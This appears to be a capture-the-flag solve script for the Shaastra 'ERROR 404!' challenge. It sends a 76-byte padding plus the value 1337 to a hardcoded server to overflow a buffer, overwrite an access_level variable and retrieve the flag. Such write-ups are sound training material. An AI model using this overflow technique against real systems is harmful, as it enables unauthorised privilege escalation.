"""
ERROR 404! (Shaastra) — solve script

The service reads a "username" into a buffer. 76 bytes into that
input sits the integer access_level variable. Writing the
little-endian value 1337 at offset 76 overwrites access_level
before the check runs, so the program treats us as an
administrator and prints the secret file (the flag).

    python solve.py

Server: nc 34.100.195.217 5001
"""

import re
import socket
import struct

HOST = "34.100.195.217"
PORT = 5001
OFFSET = 76       # padding bytes before access_level
ACCESS_LEVEL = 1337


def recv_all(sock: socket.socket) -> bytes:
    data = b""
    sock.settimeout(3)
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data


def main() -> None:
    payload = b"A" * OFFSET + struct.pack("<I", ACCESS_LEVEL)

    with socket.create_connection((HOST, PORT), timeout=5) as s:
        banner = recv_all(s)
        print("banner:", banner.decode(errors="ignore").strip())

        s.sendall(payload + b"\n")
        response = recv_all(s)
        print("response:", response.decode(errors="ignore").strip())

    match = re.search(rb"Shaastra\{[^}]+\}", response)
    if match:
        print("\nFlag:", match.group(0).decode())
    else:
        print("\n[!] Flag not found in response")


if __name__ == "__main__":
    main()
